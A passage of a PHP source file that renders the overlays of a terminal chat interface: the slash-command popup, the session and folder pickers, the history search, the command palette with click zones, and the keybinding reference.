            // as the "/" popup requires (audit 15b-16).
            $name = self::slashMenuText($row['subject']);
            $plainName = self::clipToWidth($name, max(0, $budget - 1));
            $match = new MatchResult('', $plainName, $row['score'], self::clipHighlightIndices($row['indices'], $name, $plainName));

            $reopen = self::sgrOpen($rowStyle);
            $styled = $highlighter->highlight(
                $match,
                static fn(string $run): string => $matchStyle->render($run) . $reopen,
            );

            $dir = \dirname($row['path']);
            $tail = '';
            if ($dir !== '.' && $dir !== '') {
                $room = $budget - Width::of($plainName) - 3;
                if ($room > 1) {
                    $tail = '  ' . Style::new()->foreground($theme->systemLabel)->faint()->render(self::clipToWidth(self::slashMenuText($dir) . '/', max(1, $room)));
                }
            }

            $lines[] = $rowStyle->render(($index === $selected ? '▸ ' : '  ') . $styled . $tail);
        }

        $lines = self::menuWindow($lines, $selected, $maxRows, $theme, $budget);

        return Style::new()
            ->border(ScreenReaderMode::border(Border::normal()))
            ->borderForeground($theme->border)
            ->padding(0, 1)
            ->render(implode("\n", $lines));
    }

    /**
     * TUI-1 review MINOR: the rank's indices address the UNCLIPPED subject,
     * while {@see clipToWidth()} replaces everything past its cut with one
     * `…`. Highlighter's bounds-drop already hides indices past the end, but
     * the ellipsis occupies a slot inside the clipped haystack — an index at
     * exactly the cut length would style the ellipsis instead of the matched
     * character it named (a highlight that overflows its row's truncation).
     * Re-clip to the kept prefix so a truncated row styles only what it shows.
     *
     * @param list<int> $indices
     * @return list<int>
     */
    private static function clipHighlightIndices(array $indices, string $subject, string $clipped): array
    {
        if ($indices === [] || $subject === $clipped) {
            return $indices;
        }
        $kept = max(0, mb_strlen($clipped, 'UTF-8') - 1);

        return array_values(array_filter($indices, static fn (int $index): bool => $index < $kept));
    }

    /**
     * Rows a rendered block occupies inside the frame it gets joined into.
     * '' is not painted at all — {@see renderView()} splices such blocks in
     * conditionally — so it counts zero, not the one line `explode("\n", '')`
     * would report.
     */
    private static function blockRows(string $block): int
    {
        return $block === '' ? 0 : substr_count($block, "\n") + 1;
    }

    /**
     * The two fitted right-hand pieces of one "/" popup row, as
     * [hint, description-tail] with their leading spaces included.
     *
     * The fitting order is the one README.md states (and that the popup
     * promised in its own docblock before this existed): the DESCRIPTION
     * gives up columns first - down to {@see SLASH_MENU_DESC_MIN_COLS}, so a
     * row never loses its last clue about what the command is FOR - then the
     * HINT gives up columns, and below {@see SLASH_MENU_MIN_HINT_COLS} it is
     * dropped outright and the description reclaims its columns (a
     * one-character hint stub is noise, and a row with no hint is exactly
     * what every row looked like before Phase 4). The NAME never gives
     * anything up here; {@see renderSlashMenu()} clips it only when the name
     * alone exceeds the budget.
     *
     * @return array{0: string, 1: string}
     */
    private static function fitSlashMenuRow(string $plainName, string $badge, string $description, ?string $hint, int $budget): array
    {
        $tail = ' — ' . $description;

        if ($hint === null || $hint === '') {
            return ['', self::clipToWidth($tail, max(0, $budget - Width::string('/' . $plainName . $badge)))];
        }

        $full = ' ' . $hint;

        if (Width::string($full . $tail) <= $budget - Width::string('/' . $plainName . $badge)) {
            return [$full, $tail];
        }

        // The description yields the first columns: the hint keeps all of it.
        $descRoom = $budget - Width::string('/' . $plainName . $badge . $full);
        if ($descRoom >= self::SLASH_MENU_DESC_MIN_COLS) {
            return [$full, self::clipToWidth($tail, $descRoom)];
        }

        // Below the description's floor the hint starts giving columns back.
        $hintRoom = $budget - Width::string('/' . $plainName . $badge) - self::SLASH_MENU_DESC_MIN_COLS;
        if ($hintRoom >= self::SLASH_MENU_MIN_HINT_COLS) {
            return [self::clipToWidth($full, $hintRoom), self::clipToWidth($tail, self::SLASH_MENU_DESC_MIN_COLS)];
        }

        return ['', self::clipToWidth($tail, max(0, $budget - Width::string('/' . $plainName . $badge)))];
    }

    /**
     * One piece of a "/" popup row (name, description or hint) as a single
     * control-free row: the marked-frame policy ({@see untrusted()}, which
     * also drops zone sentinels a forged spec could use to claim clicks) and
     * then {@see PaneLabel::of()}'s line-break flattening, since
     * `untrusted()` deliberately keeps LF (and maps CR to LF) while the popup
     * budgets exactly one line per row.
     */
    private static function slashMenuText(string $raw): string
    {
        return PaneLabel::of(self::untrusted($raw));
    }

    /**
     * Hard-clip one already-laid-out run of plain text to $cols columns,
     * ellipsis included, and to nothing at all when there are no columns left
     * to spend. The one clip the "/" popup uses for all three of its parts, so
     * the name, the hint and the description cannot drift into three different
     * truncation rules.
     *
     * Plain text only: it measures with {@see Width::string()} and cuts with
     * {@see Width::truncate()}, neither of which can see an SGR escape, so
     * every caller clips BEFORE it styles. The cut walks grapheme clusters, so
     * it lands on a cluster boundary and never orphans a combining mark from
     * its base.
     */
    private static function clipToWidth(string $text, int $cols): string
    {
        if ($cols <= 0) {
            return '';
        }
        if (Width::string($text) <= $cols) {
            return $text;
        }

        // Room for the ellipsis: Width::truncate() fits the kept text to
        // $cols - 1 cells so the appended "…" lands the run on exactly $cols.
        // The previous cut used mb_substr() per CODEPOINT — a base+mark pair
        // read as two, so a slice between them emitted a floating combining
        // mark (or dropped a base while its mark rode into the ellipsis).
        return Width::truncate($text, $cols - 1) . '…';
    }

    /**
     * Clip a SHORT, SCRIPT-FIXED banner row (the input-draft "↑ N lines
     * above"/"↓ N lines below" scroll indicators) to $cols, ellipsis included.
     *
     * These labels keep the raw per-codepoint {@see mb_substr()} cut the shared
     * {@see clipToWidth()} used to perform, for one reason: the row's only
     * variable part is an integer count and its widest character is a single
     * codepoint arrow (U+2191/U+2193), so there are no combining marks, ZWJ
     * runs or wide sequences for a cluster-aware cut to re-order. Routing them
     * through Width::truncate() would be a no-op on every real input while
     * silently re-flowing the shipped goldens; this documents that the ASCII
     * budget is intentional, not an oversight, and confines the codepoint cut
     * to the one call site family where it is provably equivalent.
     */
    private static function clipAsciiBanner(string $text, int $cols): string
    {
        if ($cols <= 0) {
            return '';
        }
        if (Width::string($text) <= $cols) {
            return $text;
        }

        $out = mb_substr($text, 0, max(1, $cols - 1));
        while ($out !== '' && Width::string($out) > $cols - 1) {
            $out = mb_substr($out, 0, mb_strlen($out) - 1);
        }

        return $out . '…';
    }

    /**
     * The live session picker's content, composited over the whole frame by
     * {@see render()} via {@see Veil} (section 5 E8). Returns
     * '' (nothing composited) when the picker is closed - see
     * {@see Chat::sessionPicker()}.
     *
     * Sized against the same budget every other renderer here uses
     * ({@see SHELL_CHROME_COLS} — 0 since CL-3 took the transcript shell's
     * border out, so this is the raw terminal width), because the overlay is
     * composited onto the frame the terminal paints whole. A further 4
     * columns come off for
     * {@see \SugarCraft\Code\Tui\SessionPicker::render()}'s own
     * `border()->padding(0, 1)`, which wraps AROUND the width it is handed -
     * without that subtraction the composited frame is wider than the
     * terminal, and the diff renderer paints one logical line per physical
     * row, so a wrapped row collides with the next one exactly like the
     * overflow {@see render()}'s tail clip exists to prevent. The lower
     * bounds keep the picker's separator `str_repeat()` calls non-negative
     * on a very small terminal.
     *
     * E744 WS4 changed the last paragraph of this docblock's previous
     * revision ("keyboard-driven only, and its rows carry no click ids"):
     * the picker now marks its painted rows `session-row:<n>` exactly like
     * {@see markPaletteItems()} marks the palette's, and the geometry comes
     * from the SAME {@see SessionPicker::overlayGeometry()} the click
     * whitelist re-derives, so a zone can only ever exist where a row was
     * painted.
     */
    private static function renderSessionPicker(Chat $chat, Theme $theme, RenderFrame $frame): string
    {
        $picker = $chat->sessionPicker();
        if ($picker === null) {
            return '';
        }

        [$width, $height] = SessionPicker::overlayGeometry($chat->cols(), $chat->rows(), self::SHELL_CHROME_COLS);

        $overlay = $picker->render($width, $height, $theme);
        self::recordSessionRowZones(
            $overlay,
            $picker->rowZoneLines($width, $height, $theme),
            $frame,
            $picker->selectedIndex(),
            $picker->actionSegments($width, $theme),
        );

        return $overlay;
    }

    /**
     * The `/new` folder picker, composited over the frame like the session
     * picker and sized by the same rule
     * ({@see \SugarCraft\Code\Tui\DirectoryPicker\DirectoryPicker::overlayGeometry()}),
     * every line fitted to it. Keyboard-driven — the wheel moves its
     * highlight, and painted rows answer clicks by index (D23, plan :203)
     * ({@see Chat::dirPicker()}).
     */
    private static function renderDirectoryPicker(Chat $chat, Theme $theme, RenderFrame $frame): string
    {
        $picker = $chat->dirPicker();
        if ($picker === null) {
            return '';
        }
        [$width, $height] = \SugarCraft\Code\Tui\DirectoryPicker\DirectoryPicker::overlayGeometry($chat->cols(), $chat->rows(), self::SHELL_CHROME_COLS);

        $overlay = $picker->render($width, $height, $theme);
        self::recordPlainRows($overlay, $picker->rowZoneLines($width, $height, $theme), 'dir', $frame);

        return $overlay;
    }

    /**
     * The Ctrl+G history search (plan_comparison TUI-2), composited over the
     * frame like the folder picker and sized by the same rule
     * ({@see \SugarCraft\Code\Tui\HistorySearch::overlayGeometry()}).
     * Keyboard-driven; its painted rows carry `hist-row:` click ids
     * (D23, plan :203).
     */
    private static function renderHistorySearch(Chat $chat, Theme $theme, RenderFrame $frame): string
    {
        $search = $chat->historySearch();
        if ($search === null) {
            return '';
        }
        [$width, $height] = \SugarCraft\Code\Tui\HistorySearch::overlayGeometry($chat->cols(), $chat->rows(), self::SHELL_CHROME_COLS);

        $overlay = $search->render($width, $height, $theme);
        self::recordPlainRows($overlay, $search->rowZoneLines($width, $height, $theme), 'hist', $frame);

        return $overlay;
    }

    /**
     * Visible half-open slice [start, end) of the palette result list that
     * fits `$budget` content lines and always contains `$selected`.
     *
     * @param array<int, mixed> $results
     * @return array{0:int,1:int}
     */
    private static function paletteWindow(Chat $chat, array $results, int $selected, bool $grouped, int $budget): array
    {
        $n = \count($results);
        $selected = max(0, min($selected, $n - 1));
        $keys = array_keys($results);
        $fill = static function (int $start) use ($chat, $results, $keys, $grouped, $budget, $n): int {
            $used = 0;
            $last = null;
            for ($i = $start; $i < $n; $i++) {
                $cost = 1;
                if ($grouped) {
                    $cat = $chat->paletteCategory($results[$keys[$i]]->haystack);
                    if ($cat !== null && $cat !== $last) {
                        $cost++;
                        $last = $cat;
                    }
                }
                if ($used + $cost > $budget && $i > $start) {
                    return $i;
                }
                $used += $cost;
            }

            return $n;
        };

        $start = 0;
        $end = $fill(0);
        if ($selected >= $end) {
            // Anchor the cursor near the middle of the window.
            $start = max(0, $selected - intdiv(max(1, $end), 2));
            $end = $fill($start);
            while ($selected >= $end && $start < $selected) {
                $start++;
                $end = $fill($start);
            }
            // Pull back so a short tail does not leave dead space.
            while ($start > 0 && $end === $n && $fill($start - 1) === $n) {
                $start--;
            }
        }

        return [$start, $end];
    }

    /**
     * The Ctrl+P command palette's content, composited over the whole frame
     * by {@see render()} via {@see Veil}. Returns '' (nothing composited)
     * when the palette is closed - see {@see Chat::palette()}.
     *
     * Rows come from {@see Chat::paletteMatchResults()} rather than the bare
     * label list so the matched characters can be highlighted through
     * {@see Highlighter} (§4 E3). With no query typed, the root
     * list arrives category-grouped and MRU-biased and gets a faint header
     * per category (§4 E6/E7); a typed query stays a flat relevance-ranked
     * list, headers omitted, so the best match is always the first row.
     */
    private static function renderPalette(Chat $chat, Theme $theme, RenderFrame $frame): string
    {
        $palette = $chat->palette();
        if ($palette === null) {
            return '';
        }

        $results = $chat->paletteMatchResults();
        $selected = $palette->selectedIndex;
        $grouped = $palette->query === '' && !$palette->isPicker();

        // E3 (caret-paint half): the block caret is the palette's keyboard
        // claim. Once the shell holds the keys - the abandonment declared by setPaletteAbandoned()
        // - the builder must not forge that claim, so the query line paints
        // without its tail. The input box caret is renderInput()'s own cursor
        // and keeps drawing as usual. Wire-not-delete: the box still renders
        // under hand-off; a caller that ever composites this overlay again
        // loses only the caret, never a whole frame.
        //
        // E3 (caret-POSITION half): the glyph lands at PaletteState::$queryCursor,
        // spliced between the query's halves exactly like renderInput() splices
        // the draft's - same two-pass sanitise-then-measure, same cluster snap,
        // same byte-identity when the caret is at the end (which is every state
        // the pre-E3 keys could produce, so the older captures survive).
        $caret = $frame->paletteAbandoned() ? '' : '█';
        $cleanQuery = self::untrusted($palette->query);
        $caretAt = self::snapToClusterStart(
            $cleanQuery,
            min(
                mb_strlen($cleanQuery, 'UTF-8'),
                mb_strlen(self::untrusted(
                    mb_substr($palette->query, 0, $palette->queryCursor, 'UTF-8')
                ), 'UTF-8'),
            ),
        );
        $lines = [
            '🔍 ' . mb_substr($cleanQuery, 0, $caretAt, 'UTF-8')
                . $caret
                . mb_substr($cleanQuery, $caretAt, null, 'UTF-8')
                // S-U06: the query is capped, so say so rather than eat input silently.
                . ($palette->queryAtCap() ? '…' : ''),
            '',
        ];
        /** @var array<int, string> $rows row index => the content line it produced */
        $rows = [];
        if ($results === []) {
            $lines[] = Style::new()->foreground($theme->systemLabel)->faint()->render(Lang::t('palette.no_matches'));
        } else {
            $highlighter = new Highlighter();
            // Underlined as well as recoloured: the selected row is already
            // bold userLabel, so colour alone would make its matched run
            // indistinguishable from the rest of the row.
            $matchStyle = Style::new()->foreground($theme->userLabel)->bold()->underline();
            $lastCategory = null;
            // ISS-104: the themes picker carries a ● on the row naming the
            // theme in use, so the active choice stays visible even after the
            // ▸ cursor moves away. Null outside themes mode keeps the provider
            // and model lists — and the root command list — byte-identical.
            $activePickerRow = $palette->mode === 'themes' ? $chat->activeThemeName() : null;

            // S-U01: the box is capped to the viewport. Derive-then-clamp (no
            // stored offset): the window is re-derived from selectedIndex on
            // every paint, so arrows, clicks and Enter all name a row that is
            // on the canvas. Category headers spend budget too.
            [$winStart, $winEnd] = self::paletteWindow(
                $chat,
                $results,
                $selected,
                $grouped,
                max(3, $chat->rows() - 8 - \count($lines)),
            );
            foreach ($results as $index => $result) {
                if ($index < $winStart || $index >= $winEnd) {
                    continue;
                }
                if ($grouped) {
                    $category = $chat->paletteCategory($result->haystack);
                    if ($category !== null && $category !== $lastCategory) {
                        $lines[] = Style::new()->foreground($theme->systemLabel)->faint()->render($category);
                        $lastCategory = $category;
                    }
                }

                $rowStyle = $index === $selected
                    ? Style::new()->foreground($theme->userLabel)->bold()
                    : Style::new()->foreground($theme->systemLabel);
                $reopen = self::sgrOpen($rowStyle);
                $body = $highlighter->highlight(
                    $result,
                    static fn(string $run): string => $matchStyle->render($run) . $reopen,
                );

                // C-TUI-6.j: under screen-reader mode the row is painted
                // through ScreenReaderMode::menuRow() — '> ' marks the
                // selection by TEXT (the reverse-video/▸ glyph carries no
                // signal to a reader) and ' n/of' states the row's position.
                // The active-theme dot stays on the label so it reads in
                // both modes. With the mode OFF the branch below is the
                // pre-6.j code, byte-for-byte: menuRow() is not consulted,
                // because its plain-text marker would erase the '▸ ' glyph
                // sighted users steer by.
                $active = $result->haystack === $activePickerRow;
                $row = ScreenReaderMode::enabled()
                    ? $rowStyle->render(ScreenReaderMode::menuRow(
                        $index + 1,
                        \count($results),
                        ($active ? '● ' : '') . $body,
                        $index === $selected,
                    ))
                    : $rowStyle->render((match (true) {
                        $index === $selected => '▸ ',
                        $active => '● ',
                        default => '  ',
                    }) . $body);
                $lines[] = $row;
                $rows[$index] = $row;
            }
        }

        $title = match ($palette->mode) {
            'providers' => ' ' . Lang::t('palette.title.providers') . ' ',
            // A provider name is a config key: no control or private-use rune
            // reaches the border title.
            'models' => ' ' . Lang::t('palette.title.models', ['provider' => (string) preg_replace('/\p{C}+/u', '', (string) $palette->provider)]) . ' ',
            'themes' => ' ' . Lang::t('palette.title.themes') . ' ',
            default => ' ' . Lang::t('palette.title.commands') . ' ',
        };

        $box = Style::new()
            ->border(ScreenReaderMode::border(Border::rounded()->withTitle($title)))
            ->borderForeground($theme->border)
            ->padding(1, 2)
            ->width(50)
            ->render(implode("\n", $lines));

        self::recordPaletteItemZones($box, $rows, $frame);

        return $box;
    }

    /**
     * Remember which lines of the rendered palette box are clickable rows
     * (§8 E6), for {@see markPaletteItems()} to wrap once the
     * box has been composited.
     *
     * A row is located by the content line it produced rather than by index,
     * for the reason {@see markToolCalls()} gives: the box adds border and
     * padding rows of its own, and the grouped root list interleaves faint
     * category headers between the rows. Each box line is claimed at most
     * once and the search resumes past the last claim, so two rows that
     * render identical text still map to the two lines they were emitted on.
     *
     * The WHOLE box line is recorded, borders included: it is the exact
     * substring `Veil::composite()` copies into the frame verbatim, which is
     * what lets {@see markPaletteItems()} wrap only the palette's own cells
     * instead of the full frame row (a click on the dimmed backdrop beside
     * the palette must not select a row).
     *
     * @param array<int, string> $rows row index => the content line it produced
     */
    private static function recordPaletteItemZones(string $box, array $rows, RenderFrame $frame): void
    {
        if ($rows === [] || !Chat::mouseClicksEnabled()) {
            return;
        }

        $lines = explode("\n", $box);
        $from  = 0;
        foreach ($rows as $id => $row) {
            for ($i = $from, $n = count($lines); $i < $n; $i++) {
                if (str_contains($lines[$i], $row)) {
                    $frame->recordPaletteItemZone(['id' => (string) $id, 'line' => $lines[$i]]);
                    $from                     = $i + 1;

                    break;
                }
            }
        }
    }

    /**
     * Turn each palette box line recorded by {@see recordPaletteItemZones()}
     * into a `picker-item:<index>` click zone on the ALREADY-composited frame
     * (§8 E6) — see RenderFrame::$paletteItemZones for why the mark
     * cannot happen before the composite.
     *
     * Only the box line's own cells are wrapped, not the frame row it landed
     * on, so the dimmed backdrop on either side of the palette stays inert.
     * A row whose box line is not found verbatim (the palette was clipped
     * because the terminal is narrower than the box) is simply left
     * unclickable; the arrow keys still reach it.
     */
    private static function markPaletteItems(string $shell, RenderFrame $frame): string
    {
        $zones = $frame->paletteItemZones();
        if ($zones === []) {
            return $shell;
        }

        $lines = explode("\n", $shell);
        $from  = 0;
        foreach ($zones as $zone) {
            for ($i = $from, $n = count($lines); $i < $n; $i++) {
                $at = strpos($lines[$i], $zone['line']);
                if ($at === false) {
                    continue;
                }

                $lines[$i] = substr_replace(
                    $lines[$i],
                    Mark::zone(self::PALETTE_ITEM_ZONE_PREFIX . $zone['id'], $zone['line']),
                    $at,
                    strlen($zone['line']),
                );
                $from = $i + 1;

                break;
            }
        }

        return implode("\n", $lines);
    }

    /**
     * Remember which lines of the rendered picker overlay are clickable rows
     * (WS4), for {@see markSessionRows()} to wrap once the box has been
     * composited — the palette recorder's twin, kept separate because the
     * two overlays never share a frame and the registries reset together.
     *
     * Same claim mechanics as {@see recordPaletteItemZones()}: located by the
     * content line each row produced (not by index), each overlay line
     * claimed at most once with the search resuming past the last claim, and
     * the WHOLE rendered line recorded so the mark wraps only the picker's
     * own cells, never the dimmed backdrop beside the box. The gated flag is
     * the same `CANDY_CODE_DISABLE_MOUSE_CLICKS` law as everywhere else.
     *
     * @param array<int, string>    $rows     row index => the content line it produced
     * @param array<string, string> $acts     the highlighted row's action glyphs, verb => styled glyph
     */
    private static function recordSessionRowZones(string $overlay, array $rows, RenderFrame $frame, int $selected = -1, array $acts = []): void
    {
        if ($rows === [] || !Chat::mouseClicksEnabled()) {
            return;
        }

        $lines = explode("\n", $overlay);
        $from  = 0;
        foreach ($rows as $id => $row) {
            for ($i = $from, $n = count($lines); $i < $n; $i++) {
                if (str_contains($lines[$i], $row)) {
                    $frame->recordSessionRowZone([
                        'id' => (string) $id,
                        'line' => $lines[$i],
                        'acts' => $id === $selected ? $acts : [],
                    ]);
                    $from                    = $i + 1;

                    break;
                }
            }
        }
    }

    /**
     * The session picker recorder's mechanics minus the acts cluster (D23,
     * plan :203): the same CANDY_CODE_DISABLE_MOUSE_CLICKS gate, each overlay
     * line claimed once, the search resuming past the last claim, and the
     * WHOLE rendered line recorded so the later mark wraps the box's own
     * cells rather than the backdrop. `$which` picks the registry: 'dir' for
     * the folder picker, 'hist' for the history box.
     *
     * @param array<int, string> $rows painted line per absolute row index
     */
    private static function recordPlainRows(string $overlay, array $rows, string $which, RenderFrame $frame): void
    {
        if ($rows === [] || !Chat::mouseClicksEnabled()) {
            return;
        }

        $lines = explode("\n", $overlay);
        $from  = 0;
        foreach ($rows as $id => $row) {
            for ($i = $from, $n = count($lines); $i < $n; $i++) {
                if (str_contains($lines[$i], $row)) {
                    $entry = ['id' => (string) $id, 'line' => $lines[$i]];
                    if ($which === 'dir') {
                        $frame->recordDirRowZone($entry);
                    } else {
                        $frame->recordHistoryRowZone($entry);
                    }
                    $from = $i + 1;

                    break;
                }
            }
        }
    }

    /**
     * Turn each picker overlay line recorded by {@see recordSessionRowZones()}
     * into a `session-row:<index>` click zone on the ALREADY-composited frame
     * (WS4) — see RenderFrame::$sessionRowZones for why the mark cannot happen
     * before the composite, and {@see markPaletteItems()} for the identical
     * cell-exactness and clipped-row rules.
     */
    private static function markSessionRows(string $shell, RenderFrame $frame): string
    {
        $zones = $frame->sessionRowZones();
        if ($zones === []) {
            return $shell;
        }

        $lines = explode("\n", $shell);
        $from  = 0;
        foreach ($zones as $zone) {
            for ($i = $from, $n = count($lines); $i < $n; $i++) {
                $at = strpos($lines[$i], $zone['line']);
                if ($at === false) {
                    continue;
                }

                $lines[$i] = substr_replace(
                    $lines[$i],
                    Mark::zone(self::SESSION_ROW_ZONE_PREFIX . $zone['id'], self::markSessionActs($zone['id'], $zone['line'], $zone['acts'])),
                    $at,
                    strlen($zone['line']),
                );
                $from = $i + 1;

                break;
            }
        }

        return implode("\n", $lines);
    }

    /**
     * Wrap the recorded folder-picker rows in `dir-row:<index>` click zones
     * on the already-composited frame (D23, plan :203).
     */
    private static function markDirRows(string $shell, RenderFrame $frame): string
    {
        return self::markRowsFor($shell, $frame->dirRowZones(), self::DIR_ROW_ZONE_PREFIX);
    }

    /**
     * Wrap the recorded history-box rows in `hist-row:<index>` click zones
     * on the already-composited frame (D23, plan :203).
     */
    private static function markHistoryRows(string $shell, RenderFrame $frame): string
    {
        return self::markRowsFor($shell, $frame->historyRowZones(), self::HIST_ROW_ZONE_PREFIX);
    }

    /**
     * The {@see markPaletteItems()} walk for the two plain registries added
     * by D23 (plan :203): same cell-exact claim rules — locate the recorded
     * overlay line, wrap exactly those bytes, resume the search past each
     * claim. markPaletteItems() and markSessionRows() are left untouched.
     *
     * @param list<array{id: string, line: string}> $zones
     */
    private static function markRowsFor(string $shell, array $zones, string $prefix): string
    {
        if ($zones === []) {
            return $shell;
        }

        $lines = explode("\n", $shell);
        $from  = 0;
        foreach ($zones as $zone) {
            for ($i = $from, $n = count($lines); $i < $n; $i++) {
                $at = strpos($lines[$i], $zone['line']);
                if ($at === false) {
                    continue;
                }

                $lines[$i] = substr_replace(
                    $lines[$i],
                    Mark::zone($prefix . $zone['id'], $zone['line']),
                    $at,
                    strlen($zone['line']),
                );
                $from = $i + 1;

                break;
            }
        }

        return implode("\n", $lines);
    }

    /**
     * Wrap each action glyph of the highlighted picker row in its
     * `session-act:<row>:<verb>` zone. The cluster is right-aligned, so each
     * glyph is found by its LAST occurrence, right to left (delete, pin,
     * rename), each search stopping short of the glyph wrapped before it:
     * every verb binds to its own cluster position and a search never
     * consumes bytes already claimed by a neighbour. A glyph absent from the
     * painted line (a star in a title is padded out of byte-equality by the
     * row fit; a pinned row's leading star is styled shellWarning, not the
     * cluster's shellPrimary) simply mints no zone.
     *
     * @param array<string, string> $acts verb => the styled glyph as painted
     */
    private static function markSessionActs(string $row, string $line, array $acts): string
    {
        $end = strlen($line);
        foreach (array_reverse($acts, true) as $verb => $glyph) {
            $at = strrpos(substr($line, 0, $end), $glyph);
            if ($at === false) {
                continue;
            }
            $line = substr_replace($line, Mark::zone(self::SESSION_ACT_ZONE_PREFIX . $row . ':' . $verb, $glyph), $at, strlen($glyph));
            $end = $at;
        }

        return $line;
    }

    /**
     * The opening SGR sequence of a style, with no text and no trailing
     * reset. Needed because {@see Style::render()} terminates every run with
     * a full reset: a highlighted run nested inside a coloured palette row
     * would otherwise strip the row's own colour off everything after it.
     * Re-emitting this after each highlighted run restores the row style.
     */
    private static function sgrOpen(Style $style): string
    {
        $rendered = $style->render('');
        $reset = "\x1b[0m";

        return str_ends_with($rendered, $reset)
            ? substr($rendered, 0, -strlen($reset))
            : $rendered;
    }

    /**
     * What the key column shows for one row: the shipped chord, unless the
     * `keybindings` setting has moved the binding — then its EFFECTIVE chord
     * with the shipped one in parentheses. The reference should paint the key
     * that actually fires while still naming the muscle-memory default the
     * user left behind (ISS-047 display leg); the column budget is measured
     * from the same string, so the parenthetical widens the key column and
     * never overruns the row.
     */
    private static function keyHelpChord(KeyBinding $binding): string
    {
        // Only an override or a suppression makes the chord differ from the
        // row's own. Asking chordFor() for an untouched row lands in byId(),
        // which rebuilds every row, and the reference asks twice per row per
        // frame: about 75 ms of a 193 ms frame at 175 rows, measured.
        if (!isset(KeyBindingRegistry::overrides()[$binding->id])
            && !\in_array($binding->id, KeyBindingRegistry::suppressed(), true)) {
            return $binding->keys;
        }

        $effective = KeyBindingRegistry::chordFor($binding->id);
        if ($effective === null || $effective === $binding->keys) {
            return $binding->keys;
        }

        return $effective . ' (shipped ' . $binding->keys . ')';
    }

    /**
     * The in-app keybinding reference, composited over the whole frame by
     * {@see renderView()} via {@see Veil} (Phase 8 item 2).
     * Returns '' (nothing composited) when it is closed — see
     * {@see Chat::keyHelp()}.
     *
     * Rows come from {@see KeyBindingRegistry}, the same list
     * {@see \SugarCraft\Code\Tui\KeyboardHandler} derives its claimed-chord
     * sets from, so this screen cannot describe a keyboard the app does not
     * have — the drift that made a hand-written cheat sheet not worth
     * shipping. Only {@see KeyBindingRegistry::live()} rows are painted;
     * a row marked dormant is a chord some handler claims but nothing acts
     * on, and promising it here would be worse than omitting it. A row whose
     * chord the `keybindings` setting moves shows the EFFECTIVE chord with the
     * shipped one beside it ({@see keyHelpChord()}, ISS-047 display leg).
     *
     * Sizing follows {@see renderPermissionPrompt()}'s rule — the box's OWN
     * chrome comes off the width first — and lives in
     * {@see keyHelpGeometry()}, which is also what says when the box does not
     * fit at all and why neither of its two bounds has a floor.
     */
    private static function renderKeyHelp(Chat $chat, Theme $theme, RenderFrame $frame): string
    {
        $offset = $chat->keyHelp();
        if ($offset === null) {
            $frame->noteKeyHelpMaxOffset(0);

            return '';
        }

        $geometry = self::keyHelpGeometry($chat);
        if ($geometry === null) {
            // No room for a border plus one cell of content. Nothing is drawn,
            // but Chat keeps the reference OPEN, so it appears the moment the
            // terminal (or the hosting pane) grows — the state is the user's,
            // only the space to paint it in is missing. That the reference is
            // still eating keystrokes is said on the status bar instead, by
            // renderStatusBar(), which asks this same method whether the box
            // fits: an open modal that is invisible AND silent is a stuck
            // terminal as far as the user can tell.
            $frame->noteKeyHelpMaxOffset(0);

            return '';
        }

        [$width, $boxRows] = $geometry;

        // Content rows inside the border. The footer hint is the first thing to
        // go when there is only one row to spend, since a binding is what the
        // screen is for and the hint merely restates how to leave it.
        $viewport = $boxRows - 2;
        $showHint = $viewport > 1;

        $keyCol = 0;
        foreach (KeyBindingRegistry::live() as $binding) {
            $keyCol = max($keyCol, Width::of(self::keyHelpChord($binding)));
        }
        // A pathologically narrow box truncates the KEY so that a column is
        // always left for the description and the space before it: `$room`
        // below is `$width - $keyCol - 1`, and this cap is what keeps it
        // positive. Measured (ISS-099 re-measured with the ellipsis), the
        // Enter row renders `…` at cols=5, `… …` at 7 and `E… …` at 8 — the
        // key losing characters, not the description losing its column.
        // (Under width 3 there is nothing to split and the description does go.)
        //
        // Deliberately the reverse of what happens without it: Style::width()
        // TRUNCATES the assembled line rather than wrapping it (measured: a
        // 16-column row at width 4 renders `Ente`), so dropping the cap would
        // spend the whole box on the key and lose the description entirely.
        // Both fields staying present and aligned at every width is worth more
        // than four characters of key, since neither is legible down here.
        $keyCol = min($keyCol, max(1, $width - 2));

        $keyStyle = Style::new()->foreground($theme->userLabel)->bold();
        $headerStyle = Style::new()->foreground($theme->assistantLabel)->bold();
        $descStyle = Style::new()->foreground($theme->systemLabel);
        $hintStyle = Style::new()->foreground($theme->systemLabel)->faint();

        // 'renderKeyHelp onto Help' (CC2-CHAT): each key/description row is
        // composed by the sugar-widgets Help widget — styles carried in its
        // Styles struct, the key column via its opt-in withKeyColumn pad, the
        // gap a single space. Group headers, the blank separators, and the
        // viewport paging stay here: the widget renders binding rows, not the
        // reference's layout. Byte-for-byte this replaces the hand-built
        // concat; KeyHelpTest and the width sweeps pin that unchanged.
        $help = KeyHelpWidget::new(keyDescGap: ' ')
            ->withStyles(new KeyHelpStyles(fullKey: $keyStyle, fullDesc: $descStyle))
            ->withKeyColumn($keyCol);

        /** @var list<string> $lines already-styled content rows */
        $lines = [];
        foreach (KeyBindingRegistry::grouped() as $context => $bindings) {
            if ($lines !== []) {
                $lines[] = '';
            }
            $lines[] = $headerStyle->render(self::clipWithEllipsis($context, $width));
            foreach ($bindings as $binding) {
                // ISS-099: clipWithEllipsis, not Width::truncate — a row that
                // ends mid-word said "Move the cursor one charac" at 49
                // columns with no sign the sentence went on. The ellipsis is
                // that sign.
                $key = self::clipWithEllipsis(self::keyHelpChord($binding), $keyCol);
                $room = $width - $keyCol - 1;
                $desc = $room > 0 ? self::clipWithEllipsis($binding->description, $room) : '';
                $lines[] = $help->fullHelpView([[KeyHelpBinding::new(keys: [], help: new KeyHelpRow($key, $desc))]]);
            }
        }

        // The user's OWN command bindings (plan_comparison C-EXT-5), listed
        // last under a heading of their own: they are not part of the shipped
        // reference, and the /keys scroll budget should spend a shipped row
        // before it spends theirs. The chord is shown exactly as the setting
        // spells it — there is no shipped row to relabel from.
        $commandBindings = KeyBindingRegistry::commandBindings();
        if ($commandBindings !== []) {
            if ($lines !== []) {
                $lines[] = '';
            }
            $lines[] = $headerStyle->render(self::clipWithEllipsis(Lang::t('keys.command.heading'), $width));
            foreach ($commandBindings as $id => $chord) {
                $key = self::clipWithEllipsis($chord, $keyCol);
                $room = $width - $keyCol - 1;
                $desc = $room > 0 ? self::clipWithEllipsis(
                    Lang::t('keys.command.runs', ['name' => '/' . substr($id, strlen(KeyBindingRegistry::COMMAND_BINDING_PREFIX))]),
                    $room,
                ) : '';
